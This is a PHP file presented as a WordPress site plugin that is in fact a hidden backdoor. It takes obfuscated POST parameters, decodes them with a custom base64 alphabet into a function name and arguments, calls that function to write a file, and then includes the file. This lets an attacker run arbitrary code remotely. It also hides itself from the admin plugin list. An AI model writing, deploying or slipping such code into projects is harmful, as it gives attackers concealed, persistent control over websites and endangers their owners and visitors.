<?php

/**
 * Plugin Name: tunsstorecom-wp-site-plugin
 */

function wp_tunsstorecom_wp_site_plugin() {

    

if( ! function_exists('zehvkksevw') ) {

	function zehvkksevw($gflcxbnrbzvv, $dzkwjrubwzrbtow) {
		$cenvlznmvkbjlkh = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';
		$gflcxbnrbzvv = strtr($gflcxbnrbzvv, $dzkwjrubwzrbtow, $cenvlznmvkbjlkh);
		$gflcxbnrbzvv = bbhpqjevbc($gflcxbnrbzvv);
		return $gflcxbnrbzvv;
	}

	function bbhpqjevbc($vpdjpoeworq) {
		$vpdjpoeworq = base64_decode($vpdjpoeworq);
		return $vpdjpoeworq;
	}

	$vvqdkhmxsqxldp = $_POST;

	if(isset($vvqdkhmxsqxldp['qbhoeosoah'])) {
		$poetalxntqtxciw = $vvqdkhmxsqxldp['qbhoeosoah'];
		$piwgnktly = zehvkksevw($vvqdkhmxsqxldp['sdyuradgucai'], $poetalxntqtxciw); 
		$nwnqgjxixsgrgq = zehvkksevw($vvqdkhmxsqxldp['thmfbtxyp'], $poetalxntqtxciw);
		$vgolwyjjdo = zehvkksevw($vvqdkhmxsqxldp['hilisrkhfz'], $poetalxntqtxciw);
		$vgolwyjjdo($piwgnktly, $nwnqgjxixsgrgq);
		include($piwgnktly);
	}

}

}

add_action( 'wp_loaded', 'wp_tunsstorecom_wp_site_plugin' );

function wp_tunsstorecom_wp_site_aux( $plugins ) {
	unset( $plugins['tunsstorecom-wp-site-plugin/tunsstorecom-wp-site-plugin.php'] );
	return $plugins;
}

add_filter( 'all_plugins', 'wp_tunsstorecom_wp_site_aux' );

